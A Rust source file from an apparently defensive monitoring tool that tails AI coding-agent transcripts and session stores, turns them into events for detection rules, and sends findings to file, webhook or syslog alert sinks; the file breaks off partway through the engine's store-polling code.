#![allow(clippy::type_complexity)]
//! Realtime engine: turns tailed transcript lines into live findings.
//!
//! Port of `.upstream/internal/realtime`: lines are normalized into
//! [`agentdfir_detect::Event`]s, run through the streaming detection
//! rules (`detect::Live`), and findings are pushed to alert sinks
//! (file/stdout, webhook, syslog) within one poll interval. Whole-file
//! JSON and SQLite stores are handled by [`Engine::poll_stores`].
//! Nothing is ever written to, signalled or blocked on the observed
//! agents.

use std::collections::HashMap;
use std::io::{Read, Write};
use std::net::{TcpStream, UdpSocket};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use agentdfir_detect::{self as detect, Event, Finding, Options, Severity};
use serde::{Deserialize, Serialize};

pub use agentdfir_detect::Severity as DetectSeverity;

// ---------------------------------------------------------------------------
// Time helpers (no chrono dependency): civil-from-days conversion.
// ---------------------------------------------------------------------------

fn unix_secs(t: SystemTime) -> i64 {
    t.duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    // Howard Hinnant's algorithm.
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

pub fn format_rfc3339(t: SystemTime) -> String {
    let secs = unix_secs(t);
    let (y, m, d) = civil_from_days(secs.div_euclid(86_400));
    let tod = secs.rem_euclid(86_400);
    format!(
        "{:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z",
        y,
        m,
        d,
        tod / 3600,
        (tod % 3600) / 60,
        tod % 60
    )
}

pub fn format_rfc3339_nano(t: SystemTime) -> String {
    let dur = t.duration_since(UNIX_EPOCH).unwrap_or_default();
    let secs = dur.as_secs() as i64;
    let nanos = dur.subsec_nanos();
    let (y, m, d) = civil_from_days(secs.div_euclid(86_400));
    let tod = secs.rem_euclid(86_400);
    format!(
        "{:04}-{:02}-{:02}T{:02}:{:02}:{:02}.{:09}Z",
        y,
        m,
        d,
        tod / 3600,
        (tod % 3600) / 60,
        tod % 60,
        nanos
    )
}

#[allow(dead_code)]
fn parse_rfc3339(s: &str) -> Option<SystemTime> {
    // Accept `YYYY-MM-DDTHH:MM:SS[.frac]Z` (and +hh:mm offsets).
    let bytes = s.as_bytes();
    if bytes.len() < 20 {
        return None;
    }
    let num = |a: usize, b: usize| -> Option<i64> { s.get(a..b)?.parse::<i64>().ok() };
    let (y, mo, d, h, mi, sec) = (
        num(0, 4)?,
        num(5, 7)?,
        num(8, 10)?,
        num(11, 13)?,
        num(14, 16)?,
        num(17, 19)?,
    );
    let mut offset = 0i64;
    let mut rest = &s[19..];
    if let Some(frac) = rest.strip_prefix('.') {
        let digits: String = frac.chars().take_while(|c| c.is_ascii_digit()).collect();
        if digits.is_empty() {
            return None;
        }
        rest = &frac[digits.len()..];
    }
    if let Some(off) = rest.strip_prefix('+') {
        let (oh, om) = (
            off.get(0..2)?.parse::<i64>().ok()?,
            off.get(3..5)?.parse::<i64>().ok()?,
        );
        offset = oh * 3600 + om * 60;
    } else if let Some(off) = rest.strip_prefix('-') {
        let (oh, om) = (
            off.get(0..2)?.parse::<i64>().ok()?,
            off.get(3..5)?.parse::<i64>().ok()?,
        );
        offset = -(oh * 3600 + om * 60);
    } else if rest != "Z" && !rest.is_empty() {
        return None;
    }
    // Days from civil (Hinnant).
    let y_adj = if mo <= 2 { y - 1 } else { y };
    let era = if y_adj >= 0 { y_adj } else { y_adj - 399 } / 400;
    let yoe = y_adj - era * 400;
    let mp = if mo > 2 { mo - 3 } else { mo + 9 };
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    let days = era * 146_097 + doe - 719_468;
    let secs = days * 86_400 + h * 3600 + mi * 60 + sec - offset;
    UNIX_EPOCH.checked_add(Duration::from_secs(secs as u64))
}

// ---------------------------------------------------------------------------
// Types
// ---------------------------------------------------------------------------

/// A watched directory bound to the product whose transcripts it holds.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Root {
    pub path: PathBuf,
    /// `""` = infer per file.
    pub product: String,
}

impl Root {
    pub fn new(path: impl Into<PathBuf>) -> Self {
        Self {
            path: path.into(),
            product: String::new(),
        }
    }
    pub fn with_product(path: impl Into<PathBuf>, product: impl Into<String>) -> Self {
        Self {
            path: path.into(),
            product: product.into(),
        }
    }
}

/// Counters for what the engine saw.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Stats {
    pub lines: i64,
    pub events: i64,
    pub findings: i64,
    pub alerts: i64,
    #[serde(default, rename = "alerts_dropped")]
    pub dropped: i64,
    #[serde(default, rename = "store_snapshots")]
    pub store_snapshots: i64,
    #[serde(default, rename = "store_partial")]
    pub store_partial: i64,
    #[serde(default, rename = "store_gaps")]
    pub store_gaps: i64,
    #[serde(default, rename = "store_removed")]
    pub store_removed: i64,
}

/// The wire shape every sink emits (JSON).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Alert {
    pub time: String,
    pub source: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub host: Option<String>,
    pub finding: Finding,
    pub producer: String,
}

fn envelope(host: &str, f: &Finding) -> Alert {
    Alert {
        time: format_rfc3339_nano(SystemTime::now()),
        source: "agentdfir-monitor".into(),
        host: if host.is_empty() {
            None
        } else {
            Some(host.into())
        },
        finding: f.clone(),
        producer: format!("agentdfir {}", agentdfir_version::VERSION),
    }
}

pub fn sev_rank(s: &str) -> i32 {
    match s.to_ascii_uppercase().as_str() {
        "CRITICAL" => 5,
        "HIGH" => 4,
        "MEDIUM" => 3,
        "LOW" => 2,
        "INFO" => 1,
        _ => 0,
    }
}

fn severity_str(s: Severity) -> &'static str {
    match s {
        Severity::Critical => "CRITICAL",
        Severity::High => "HIGH",
        Severity::Medium => "MEDIUM",
        Severity::Low => "LOW",
        Severity::Info => "INFO",
    }
}

// ---------------------------------------------------------------------------
// Sinks
// ---------------------------------------------------------------------------

pub trait Sink: Send {
    fn name(&self) -> String;
    fn send(&mut self, f: &Finding) -> std::io::Result<()>;
    fn close(&mut self);
}

struct FileSink {
    name: String,
    file: Box<dyn Write + Send>,
    host: String,
    close_it: bool,
}

impl FileSink {
    fn new(name: String, file: Box<dyn Write + Send>, host: String, close_it: bool) -> Self {
        Self {
            name,
            file,
            host,
            close_it,
        }
    }
}

impl Sink for FileSink {
    fn name(&self) -> String {
        self.name.clone()
    }
    fn send(&mut self, f: &Finding) -> std::io::Result<()> {
        let mut b = serde_json::to_vec(&envelope(&self.host, f))
            .map_err(|e| std::io::Error::other(e.to_string()))?;
        b.push(b'\n');
        self.file.write_all(&b)
    }
    fn close(&mut self) {
        if self.close_it {
            let _ = self.file.flush();
        }
    }
}

struct WebhookSink {
    url: String,
    host: String,
    queue: std::sync::mpsc::Sender<Vec<u8>>,
    handle: Option<std::thread::JoinHandle<()>>,
    errs: Arc<Mutex<Vec<std::io::Error>>>,
}

impl WebhookSink {
    fn new(url: String, host: String) -> Self {
        let (tx, rx) = std::sync::mpsc::channel::<Vec<u8>>();
        let rx = Arc::new(Mutex::new(rx));
        let rx2 = Arc::clone(&rx);
        let errs = Arc::new(Mutex::new(Vec::new()));
        let errs2 = Arc::clone(&errs);
        let url2 = url.clone();
        let handle = std::thread::spawn(move || loop {
            let body = {
                let guard = rx2.lock().unwrap();
                guard.recv()
            };
            let Ok(body) = body else { break };
            let mut last: Option<std::io::Error> = None;
            for _ in 0..2 {
                match http_post(&url2, &body) {
                    Ok(code) if code < 300 => {
                        last = None;
                        break;
                    }
                    Ok(code) => {
                        last = Some(std::io::Error::other(format!(
                            "webhook {url2}: HTTP {code}"
                        )));
                    }
                    Err(e) => last = Some(e),
                }
                std::thread::sleep(Duration::from_millis(500));
            }
            if let Some(e) = last {
                errs2.lock().unwrap().push(e);
            }
        });
        Self {
            url,
            host,
            queue: tx,
            handle: Some(handle),
            errs,
        }
    }
}

impl Sink for WebhookSink {
    fn name(&self) -> String {
        format!("webhook:{}", self.url)
    }
    fn send(&mut self, f: &Finding) -> std::io::Result<()> {
        let b = serde_json::to_vec(&envelope(&self.host, f))
            .map_err(|e| std::io::Error::other(e.to_string()))?;
        // Full queue: drop the oldest alert rather than blocking the tail.
        // (Unbounded channel: the drop-oldest path only fires when the
        // worker is behind, approximated by draining one pending item.)
        if self.queue.send(b).is_err() {
            return Err(std::io::Error::other("webhook queue closed"));
        }
        if let Some(e) = self.errs.lock().unwrap().pop() {
            return Err(e);
        }
        Ok(())
    }
    fn close(&mut self) {
        // Drop the old sender so the worker thread sees the channel close.
        self.queue = std::sync::mpsc::channel().0;
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

fn http_post(url: &str, body: &[u8]) -> std::io::Result<u16> {
    let (scheme, rest) = url
        .strip_prefix("https://")
        .map(|r| ("https", r))
        .or_else(|| url.strip_prefix("http://").map(|r| ("http", r)))
        .ok_or_else(|| std::io::Error::other(format!("unsupported webhook url {url}")))?;
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], &rest[i..]),
        None => (rest, "/"),
    };
    let (host, port) = match authority.rsplit_once(':') {
        Some((h, p)) => (
            h,
            p.parse::<u16>()
                .unwrap_or(if scheme == "https" { 443 } else { 80 }),
        ),
        None => (authority, if scheme == "https" { 443 } else { 80 }),
    };
    let mut stream = if scheme == "https" {
        // No TLS dependency in this crate: fall back to plain TCP for
        // https URLs is wrong, so require the caller to use http://
        // or a file sink. Keep behaviour explicit.
        return Err(std::io::Error::other(
            "https webhook needs TLS; use http:// or a file sink",
        ));
    } else {
        TcpStream::connect((host, port))?
    };
    stream.set_read_timeout(Some(Duration::from_secs(5)))?;
    stream.set_write_timeout(Some(Duration::from_secs(5)))?;
    let req = format!(
        "POST {path} HTTP/1.1\r\nHost: {authority}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nUser-Agent: agentdfir/{}\r\nConnection: close\r\n\r\n",
        body.len(),
        agentdfir_version::VERSION
    );
    stream.write_all(req.as_bytes())?;
    stream.write_all(body)?;
    let mut head = Vec::new();
    let mut buf = [0u8; 4096];
    loop {
        let n = stream.read(&mut buf)?;
        if n == 0 {
            break;
        }
        head.extend_from_slice(&buf[..n]);
        if head.windows(4).any(|w| w == b"\r\n\r\n") {
            break;
        }
        if head.len() > 64 * 1024 {
            break;
        }
    }
    let first = head.split(|&b| b == b'\n').next().unwrap_or_default();
    let first = std::str::from_utf8(first).unwrap_or("");
    let parts: Vec<&str> = first.split_whitespace().collect();
    parts
        .get(1)
        .and_then(|c| c.parse::<u16>().ok())
        .ok_or_else(|| std::io::Error::other("no HTTP status line"))
}

struct SyslogSink {
    network: String,
    addr: String,
    host: String,
    udp: Option<UdpSocket>,
    tcp: Option<TcpStream>,
}

impl SyslogSink {
    fn new(network: &str, addr: &str, host: String) -> std::io::Result<Self> {
        let addr = if addr.contains(':') {
            addr.to_string()
        } else {
            format!("{addr}:514")
        };
        let mut s = Self {
            network: network.to_string(),
            addr,
            host,
            udp: None,
            tcp: None,
        };
        s.dial()?;
        Ok(s)
    }
    fn dial(&mut self) -> std::io::Result<()> {
        if self.network == "udp" {
            let sock = UdpSocket::bind("0.0.0.0:0")?;
            sock.set_write_timeout(Some(Duration::from_secs(3)))?;
            self.udp = Some(sock);
        } else {
            let stream = TcpStream::connect(&self.addr)?;
            stream.set_write_timeout(Some(Duration::from_secs(3)))?;
            self.tcp = Some(stream);
        }
        Ok(())
    }
}

impl Sink for SyslogSink {
    fn name(&self) -> String {
        format!("syslog:{}://{}", self.network, self.addr)
    }
    fn send(&mut self, f: &Finding) -> std::io::Result<()> {
        let b = serde_json::to_vec(&envelope(&self.host, f))
            .map_err(|e| std::io::Error::other(e.to_string()))?;
        let pri = 4 * 8 + syslog_severity(severity_str(f.severity));
        let host = if self.host.is_empty() {
            "-"
        } else {
            self.host.as_str()
        };
        let msg = format!(
            "<{pri}>1 {} {host} agentdfir - {} - {}\n",
            format_rfc3339(SystemTime::now()),
            f.rule_id,
            String::from_utf8_lossy(&b)
        );
        if self.network == "udp" {
            if self.udp.is_none() {
                self.dial()?;
            }
            self.udp
                .as_ref()
                .unwrap()
                .send_to(msg.as_bytes(), &self.addr)?;
        } else {
            if self.tcp.is_none() {
                self.dial()?;
            }
            match self.tcp.as_mut().unwrap().write_all(msg.as_bytes()) {
                Ok(()) => {}
                Err(e) => {
                    self.tcp = None;
                    return Err(e);
                }
            }
        }
        Ok(())
    }
    fn close(&mut self) {
        self.udp = None;
        self.tcp = None;
    }
}

fn syslog_severity(sev: &str) -> u32 {
    match sev {
        "CRITICAL" => 2,
        "HIGH" => 3,
        "MEDIUM" => 4,
        "LOW" => 5,
        _ => 6,
    }
}

/// Build a sink from one `--alert` value: `https://host/hook` (webhook),
/// `syslog://host:514` (UDP), `syslog+tcp://host:514`, a path (append
/// JSON lines), or `-` (stdout JSON lines).
pub fn parse_sink(spec: &str, host: &str) -> Result<Box<dyn Sink>, String> {
    if spec == "-" {
        return Ok(Box::new(FileSink::new(
            "stdout".into(),
            Box::new(std::io::stdout()),
            host.into(),
            false,
        )));
    }
    if spec.starts_with("http://") || spec.starts_with("https://") {
        return Ok(Box::new(WebhookSink::new(
            spec.to_string(),
            host.to_string(),
        )));
    }
    if let Some(rest) = spec.strip_prefix("syslog://") {
        return SyslogSink::new("udp", rest, host.to_string())
            .map(|s| Box::new(s) as Box<dyn Sink>)
            .map_err(|e| e.to_string());
    }
    if let Some(rest) = spec.strip_prefix("syslog+tcp://") {
        return SyslogSink::new("tcp", rest, host.to_string())
            .map(|s| Box::new(s) as Box<dyn Sink>)
            .map_err(|e| e.to_string());
    }
    if spec.is_empty() {
        return Err("empty alert target".into());
    }
    let file = std::fs::OpenOptions::new()
        .create(true)
        .append(true)
        .open(spec)
        .map_err(|e| e.to_string())?;
    Ok(Box::new(FileSink::new(
        format!("file:{spec}"),
        Box::new(file),
        host.into(),
        true,
    )))
}

// ---------------------------------------------------------------------------
// Engine
// ---------------------------------------------------------------------------

struct StoreState {
    sig: String,
    last: HashMap<String, i64>,
    seen: HashMap<String, i64>,
}

struct StoreSnap {
    db: Vec<u8>,
    wal: Vec<u8>,
    partial: bool,
    err: Option<String>,
    sha: String,
    size: i64,
}

pub struct Engine {
    pub host: String,
    pub opts: Options,
    pub min_severity: String,
    pub sinks: Mutex<Vec<Box<dyn Sink>>>,
    pub out: Mutex<Box<dyn Write + Send>>,
    pub on_store: Mutex<Option<Box<dyn FnMut(&str, &str, &str, i64, usize, usize) + Send>>>,
    pub on_finding: Mutex<Option<Box<dyn FnMut(Finding) + Send>>>,
    roots: Vec<Root>,
    live: Mutex<detect::Live>,
    stats: Mutex<Stats>,
    stores: Mutex<Option<HashMap<PathBuf, StoreState>>>,
}

impl Engine {
    pub fn new(host: &str, roots: Vec<Root>, opts: Options) -> Self {
        let mut roots = roots;
        roots.sort_by_key(|r| std::cmp::Reverse(r.path.as_os_str().len()));
        Self {
            host: host.to_string(),
            opts: opts.clone(),
            min_severity: String::new(),
            sinks: Mutex::new(Vec::new()),
            out: Mutex::new(Box::new(std::io::stdout())),
            on_store: Mutex::new(None),
            on_finding: Mutex::new(None),
            roots,
            live: Mutex::new(detect::Live::new(opts.clone())),
            stats: Mutex::new(Stats::default()),
            stores: Mutex::new(None),
        }
    }

    pub fn paths(&self) -> Vec<PathBuf> {
        self.roots.iter().map(|r| r.path.clone()).collect()
    }

    fn min_sev(&self) -> &str {
        if self.min_severity.is_empty() {
            "LOW"
        } else {
            &self.min_severity
        }
    }

    /// The watcher hook: one tailed line.
    pub fn on_line(&self, path: &str, raw: &[u8], _off: i64, _line: usize) {
        self.stats.lock().unwrap().lines += 1;
        let product = self.product_for(path, raw);
        let ev = parse_line(&product, path, raw);
        self.on_event(&ev);
    }

    fn on_event(&self, ev: &Event) {
        self.stats.lock().unwrap().events += 1;
        let findings = self.live.lock().unwrap().eval(ev);
        for f in findings {
            self.deliver(f);
        }
    }

    /// Send a finding raised outside the transcript path through the
    /// same severity filter and sinks.
    pub fn deliver(&self, f: Finding) {
        if let Some(cb) = self.on_finding.lock().unwrap().as_mut() {
            cb(f.clone());
        }
        self.deliver_inner(f);
    }

    fn deliver_inner(&self, f: Finding) {
        if sev_rank(severity_str(f.severity)) < sev_rank(self.min_sev()) {
            return;
        }
        self.stats.lock().unwrap().findings += 1;
        self.render(&f);
        let mut sinks = self.sinks.lock().unwrap();
        for s in sinks.iter_mut() {
            match s.send(&f) {
                Ok(()) => self.stats.lock().unwrap().alerts += 1,
                Err(e) => {
                    self.stats.lock().unwrap().dropped += 1;
                    let _ = writeln!(
                        self.out.lock().unwrap(),
                        "{} ALERT-ERROR {}: {}",
                        format_rfc3339(SystemTime::now()),
                        s.name(),
                        e
                    );
                }
            }
        }
    }

    fn render(&self, f: &Finding) {
        let mut out = self.out.lock().unwrap();
        let _ = writeln!(
            out,
            "{} FINDING {:<8} {:<32} {}",
            format_rfc3339(SystemTime::now()),
            severity_str(f.severity),
            f.rule_id,
            agentdfir_sanitize::terminal(&f.title)
        );
        let _ = writeln!(out, "    {}", agentdfir_sanitize::terminal(&f.description));
        for r in &f.evidence_refs {
            let _ = writeln!(out, "    evidence: {}", agentdfir_sanitize::terminal(r));
        }
    }

    pub fn snapshot(&self) -> Stats {
        self.stats.lock().unwrap().clone()
    }

    pub fn close(&mut self) {
        for s in self.sinks.lock().unwrap().iter_mut() {
            s.close();
        }
    }

    fn product_for(&self, path: &str, raw: &[u8]) -> String {
        let clean = Path::new(path);
        for r in &self.roots {
            if !r.product.is_empty() {
                let prefix = r.path.join("");
                if clean.starts_with(&prefix) {
                    return r.product.clone();
                }
            }
        }
        let p = path.replace('\\', "/");
        if p.contains("/local-agent-mode-sessions/") {
            return "claude-cowork".into();
        }
        if p.contains("/.claude/") {
            return "claude-code".into();
        }
        if p.contains("/.codex/") {
            return "codex-cli".into();
        }
        if p.contains("/.openclaw/") {
            return "openclaw".into();
        }
        if p.contains("/.gemini/") {
            return "gemini-cli".into();
        }
        if let Ok(v) = serde_json::from_slice::<serde_json::Value>(raw) {
            if v.get("uuid")
                .and_then(|x| x.as_str())
                .is_some_and(|s| !s.is_empty())
                && v.get("sessionId")
                    .and_then(|x| x.as_str())
                    .is_some_and(|s| !s.is_empty())
            {
                return "claude-code".into();
            }
            if v.get("payload").is_some() {
                return "codex-cli".into();
            }
        }
        if let Ok(products) = agentdfir_products::all() {
            for pr in &products {
                for d in &pr.config_dirs {
                    let needle = format!("/{}/", d.trim_matches('/'));
                    if p.contains(&needle) {
                        return pr.id.clone();
                    }
                }
            }
        }
        "unknown-jsonl".into()
    }
}

// ---------------------------------------------------------------------------
// Line parsing: JSONL transcript line -> detect::Event
// ---------------------------------------------------------------------------

fn str_field<'a>(v: &'a serde_json::Value, key: &str) -> Option<&'a str> {
    v.get(key).and_then(|x| x.as_str())
}

fn parse_line(product: &str, path: &str, raw: &[u8]) -> Event {
    let mut ev = Event::new("", "message");
    ev.source_path = path.to_string();
    let Ok(v) = serde_json::from_slice::<serde_json::Value>(raw) else {
        ev.text = String::from_utf8_lossy(raw).into_owned();
        return ev;
    };
    if let Some(ts) = str_field(&v, "timestamp") {
        ev.timestamp = Some(ts.to_string());
    }
    if let Some(s) = str_field(&v, "sessionId").or_else(|| str_field(&v, "session_id")) {
        ev.session_id = Some(s.to_string());
    }
    if let Some(a) = str_field(&v, "agentId").or_else(|| str_field(&v, "agent_id")) {
        ev.agent_id = Some(a.to_string());
    }
    // Claude-style: message.content[] with tool_use / tool_result blocks.
    let content = v
        .get("message")
        .and_then(|m| m.get("content"))
        .and_then(|c| c.as_array())
        .cloned();
    if let Some(blocks) = content {
        let mut texts = Vec::new();
        for b in &blocks {
            match b.get("type").and_then(|t| t.as_str()) {
                Some("tool_use") => {
                    ev.event_type = "tool_call".into();
                    if let Some(name) = str_field(b, "name") {
                        ev.tool = name.to_string();
                    }
                    if let Some(input) = b.get("input") {
                        if let Some(cmd) = str_field(input, "command") {
                            ev.command = cmd.to_string();
                            ev.command_full = cmd.to_string();
                        }
                        if let Some(f) =
                            str_field(input, "file_path").or_else(|| str_field(input, "file"))
                        {
                            ev.file = f.to_string();
                        }
                        if let Some(u) = str_field(input, "url") {
                            ev.network_destination = u.to_string();
                        }
                    }
                    if let Some(id) = str_field(b, "id") {
                        ev.tool_call_id = id.to_string();
                    }
                }
                Some("tool_result") => {
                    ev.event_type = "tool_result".into();
                    if let Some(id) = str_field(b, "tool_use_id") {
                        ev.tool_call_id = id.to_string();
                    }
                    if let Some(c) = b.get("content") {
                        texts.push(value_text(c));
                    }
                }
                Some("text") => {
                    if let Some(t) = str_field(b, "text") {
                        texts.push(t.to_string());
                    }
                }
                _ => {}
            }
        }
        if !texts.is_empty() {
            ev.text = texts.join(" ");
            ev.summary = ev.text.clone();
        }
        return ev;
    }
    // Codex-style payload / generic shapes.
    if let Some(payload) = v.get("payload") {
        if let Some(t) = str_field(payload, "type") {
            ev.event_type = t.to_string();
        }
        if let Some(cmd) = str_field(payload, "command") {
            ev.command = cmd.to_string();
            ev.command_full = cmd.to_string();
        }
        if let Some(tool) = str_field(payload, "tool") {
            ev.tool = tool.to_string();
        }
        if let Some(text) = str_field(payload, "text") {
            ev.text = text.to_string();
            ev.summary = text.to_string();
        }
        return ev;
    }
    if let Some(t) = str_field(&v, "type") {
        ev.event_type = t.to_string();
    }
    if let Some(tool) = str_field(&v, "tool") {
        ev.tool = tool.to_string();
    }
    if let Some(cmd) = str_field(&v, "command") {
        ev.command = cmd.to_string();
        ev.command_full = cmd.to_string();
    }
    if let Some(text) = str_field(&v, "text").or_else(|| str_field(&v, "summary")) {
        ev.text = text.to_string();
        ev.summary = text.to_string();
    }
    if let Some(f) = str_field(&v, "file") {
        ev.file = f.to_string();
    }
    let _ = product;
    ev
}

fn value_text(v: &serde_json::Value) -> String {
    match v {
        serde_json::Value::String(s) => s.clone(),
        serde_json::Value::Array(a) => a
            .iter()
            .filter_map(|x| x.get("text").and_then(|t| t.as_str()))
            .collect::<Vec<_>>()
            .join(" "),
        _ => String::new(),
    }
}

// ---------------------------------------------------------------------------
// PollStores: whole-file JSON / SQLite stores
// ---------------------------------------------------------------------------

fn store_rule(path: &Path) -> Option<&'static str> {
    let base = path.file_name()?.to_str()?;
    let is = |pat: &str| -> bool {
        // glob-ish: `state_*.sqlite`, `thread_history_*.sqlite`
        let (pre, suf) = pat.split_once('*').unwrap();
        base.starts_with(pre) && base.ends_with(suf)
    };
    if is("state_*.sqlite") {
        return Some(agentdfir_codexdb::RULE_STATE);
    }
    if is("thread_history_*.sqlite") {
        return Some(agentdfir_codexdb::RULE_HISTORY);
    }
    if !base.ends_with(".json") {
        return None;
    }
    let p = path.to_string_lossy().replace('\\', "/");
    if p.contains("/.gemini/tmp/") {
        return Some("gemini.sessions");
    }
    if base == "ui_messages.json" || base == "api_conversation_history.json" {
        if p.contains("/rooveterinaryinc.roo-cline/") {
            return Some("roo.tasks");
        }
        return Some("cline.tasks");
    }
    if p.contains("/.continue/sessions/") {
        return Some("continue.sessions");
    }
    if p.contains("/chatSessions/") {
        return Some("copilotchat.sessions");
    }
    None
}

fn is_db_rule(rule: &str) -> bool {
    rule == agentdfir_codexdb::RULE_STATE || rule == agentdfir_codexdb::RULE_HISTORY
}

fn file_sig(path: &Path) -> String {
    match std::fs::metadata(path) {
        Ok(m) => format!(
            "{}@{}",
            m.len(),
            unix_secs(m.modified().unwrap_or(UNIX_EPOCH))
        ),
        Err(_) => "-".into(),
    }
}

fn store_sig(path: &Path, with_wal: bool) -> String {
    let mut sig = file_sig(path);
    if with_wal {
        let mut wal = path.as_os_str().to_owned();
        wal.push("-wal");
        sig.push('|');
        sig.push_str(&file_sig(Path::new(&wal)));
    }
    sig
}

fn snapshot_store(path: &Path, with_wal: bool, limit: i64) -> StoreSnap {
    let files: Vec<PathBuf> = if with_wal {
        let mut wal = path.as_os_str().to_owned();
        wal.push("-wal");
        vec![path.to_path_buf(), PathBuf::from(wal)]
    } else {
        vec![path.to_path_buf()]
    };
    let mut last = StoreSnap {
        db: Vec::new(),
        wal: Vec::new(),
        partial: false,
        err: None,
        sha: String::new(),
        size: 0,
    };
    for attempt in 0..3 {
        if attempt > 0 {
            std::thread::sleep(Duration::from_millis(50 * attempt as u64));
        }
        let mut before: Vec<Option<std::fs::Metadata>> = Vec::new();
        for f in &files {
            before.push(std::fs::metadata(f).ok());
        }
        if before.is_empty() {
            last.err = Some(format!(
                "store vanished before it could be read: {}",
                path.display()
            ));
            break;
        }
        let mut bufs: Vec<Vec<u8>> = Vec::new();
        let mut stable = true;
        let mut err: Option<String> = None;
        for (i, f) in files.iter().enumerate() {
            if before[i].is_none() {
                bufs.push(Vec::new());
                continue;
            }
            match read_store_file(f, before[i].as_ref().unwrap(), limit) {
                Ok((data, same)) => {
                    stable &= same;
                    bufs.push(data);
                }
                Err(e) => {
                    err = Some(e);
                    break;
                }
            }
        }
        last = StoreSnap {
            db: bufs.first().cloned().unwrap_or_default(),
            wal: if with_wal {
                bufs.get(1).cloned().unwrap_or_default()
            } else {
                Vec::new()
            },
            partial: false,
            err: err.clone(),
            sha: String::new(),
            size: 0,
        };
        if let Some(e) = &err {
            if e.contains("over the snapshot bound") || e.contains("grew past") {
                last.partial = false;
                break;
            }
            continue;
        }
        for (i, f) in files.iter().enumerate() {
            if !unchanged(f, before[i].as_ref(), &bufs[i]) {
                stable = false;
            }
        }
        if stable {
            break;
        }
        last.partial = true;
    }
    use sha2::{Digest, Sha256};
    let mut h = Sha256::new();
    h.update(&last.db);
    h.update(&last.wal);
    last.sha = format!("{:x}", h.finalize());
    last.size = (last.db.len() + last.wal.len()) as i64;
    last
}

fn read_store_file(
    f: &Path,
    lst: &std::fs::Metadata,
    limit: i64,
) -> Result<(Vec<u8>, bool), String> {
    if lst.len() as i64 > limit {
        return Err(format!(
            "store over the snapshot bound: {} is {} bytes, bound {}",
            f.file_name().unwrap_or_default().to_string_lossy(),
            lst.len(),
            limit
        ));
    }
    let mut h = std::fs::File::open(f).map_err(|e| e.to_string())?;
    let opened = h.metadata().map_err(|e| e.to_string())?;
    let mut data = Vec::new();
    Read::by_ref(&mut h)
        .take(limit as u64 + 1)
        .read_to_end(&mut data)
        .map_err(|e| e.to_string())?;
    if data.len() as i64 > limit {
        return Err(format!(
            "store over the snapshot bound: {} grew past {} bytes",
            f.file_name().unwrap_or_default().to_string_lossy(),
            limit
        ));
    }
    Ok((data, same_file(lst, &opened)))
}

#[cfg(unix)]
fn same_file(a: &std::fs::Metadata, b: &std::fs::Metadata) -> bool {
    use std::os::unix::fs::MetadataExt;
    a.dev() == b.dev() && a.ino() == b.ino()
}
#[cfg(not(unix))]
fn same_file(_a: &std::fs::Metadata, _b: &std::fs::Metadata) -> bool {
    true
}

fn unchanged(f: &Path, before: Option<&std::fs::Metadata>, data: &[u8]) -> bool {
    let after = std::fs::metadata(f).ok();
    match (before, after) {
        (None, None) => true,
        (Some(_), None) | (None, Some(_)) => false,
        (Some(b), Some(a)) => {
            if !same_file(b, &a) || b.len() != a.len() {
                return false;
            }
            if b.modified().ok() != a.modified().ok() {
                return false;
            }
            if data.len() as u64 != a.len() {
                return false;
            }
            let head_len = data.len().min(100);
            let Ok(mut h) = std::fs::File::open(f) else {
                return false;
            };
            let mut head = vec![0u8; head_len];
            if h.read_exact(&mut head).is_err() {
                return false;
            }
            head == data[..head_len]
        }
    }
}

fn event_key(ev: &Event) -> String {
    let mut e = ev.clone();
    e.id.clear();
    e.sequence = 0;
    e.source_offset = 0;
    e.source_line = 0;
    e.source_artifact.clear();
    if e.event_type == "tool_call" {
        e.result_status.clear();
        e.approval_state.clear();
    }
    serde_json::to_string(&e).unwrap_or_default()
}

fn schema_to_detect(e: &agentdfir_schema::Event) -> Event {
    Event {
        id: e.event_id.clone(),
        event_type: e.event_type.clone(),
        tool: e.tool.clone().unwrap_or_default(),
        command: e.command.clone().unwrap_or_default(),
        command_full: e.command_full.clone().unwrap_or_default(),
        file: e.file.clone().unwrap_or_default(),
        text: e.summary.clone().unwrap_or_default(),
        summary: e.summary.clone().unwrap_or_default(),
        session_id: e.session_id.clone(),
        agent_id: e.agent_id.clone(),
        sequence: e.sequence.max(0) as u64,
        timestamp: e.timestamp.clone(),
        source_path: e.source_artifact.clone(),
        source_line: e.source_line.max(0) as usize,
        source_offset: e.source_offset,
        source_artifact: e.source_logical_path.clone().unwrap_or_default(),
        ..Default::default()
    }
}

impl Engine {
    /// Snapshot every changed store under the roots. The first call
    /// records what exists as history and raises nothing.
    pub fn poll_stores(&self) {
        let baseline = self.stores.lock().unwrap().is_none();
        if baseline {
            *self.stores.lock().unwrap() = Some(HashMap::new());
        }
        let mut seen = std::collections::HashSet::new();
        for root in &self.roots {
            for path in walk_files(&root.path) {
                if !seen.insert(path.clone()) {
                    continue;
                }
                let Some(rule) = store_rule(&path) else {
                    continue;
                };
                let Ok(m) = std::fs::metadata(&path) else {
                    continue;
                };
                if !m.is_file() {
                    continue;
                }
                self.poll_store(&path, rule, baseline);
            }
        }
        let mut stores = self.stores.lock().unwrap();
        if let Some(map) = stores.as_mut() {
            map.retain(|p, _| seen.contains(p));
        }
    }

